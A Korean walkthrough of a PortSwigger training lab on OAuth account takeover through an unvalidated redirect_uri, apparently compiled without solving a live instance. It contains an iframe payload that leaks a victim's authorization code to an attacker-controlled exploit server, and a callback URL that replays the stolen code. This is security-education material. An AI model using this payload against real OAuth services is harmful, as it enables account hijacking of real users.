# redirect_uri를 이용한 OAuth 계정 탈취

- 원문: [Lab](https://portswigger.net/web-security/oauth/lab-oauth-account-hijacking-via-redirect-uri)
- 난이도: 🟡 중급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수, 차단 목록 등 구체적인 값은 인스턴스마다 다를 수 있으니 직접 확인하며 맞추세요.

## 목표

redirect_uri로 OAuth 계정 탈취.

## 풀이

`redirect_uri` 검증이 없어 인가 코드를 공격자 서버로 유출시킨 뒤, 그 코드로 피해자 세션을 완성한다.

1. OAuth 로그인 후, 재로그인 시 즉시 로그인됨(OAuth 세션 유지) 확인. 최근 `GET /auth?client_id=[...]`를 Repeater로 보낸다.
2. `redirect_uri`를 임의 값으로 바꿔도 에러 없이 리다이렉트에 반영됨을 확인.
3. 익스플로잇 서버 `/exploit`에 인가 요청 iframe을 만들어 `redirect_uri`를 익스플로잇 서버로:

```html
<iframe src="https://oauth-YOUR-OAUTH-SERVER-ID.oauth-server.net/auth?client_id=YOUR-LAB-CLIENT-ID&redirect_uri=https://YOUR-EXPLOIT-SERVER-ID.exploit-server.net&response_type=code&scope=openid%20profile%20email"></iframe>
```

4. 피해자에게 전달하고 access log에서 피해자의 `code`를 복사한다.
5. 로그아웃 후 그 코드로 콜백을 완성:

```
https://YOUR-LAB-ID.web-security-academy.net/oauth-callback?code=STOLEN-CODE
```

관리자로 로그인되면 패널에서 carlos 삭제.

## 포인트

- `redirect_uri` 미검증 → 인가 코드를 외부로 유출. 유출한 코드로 콜백을 완성해 계정 탈취.
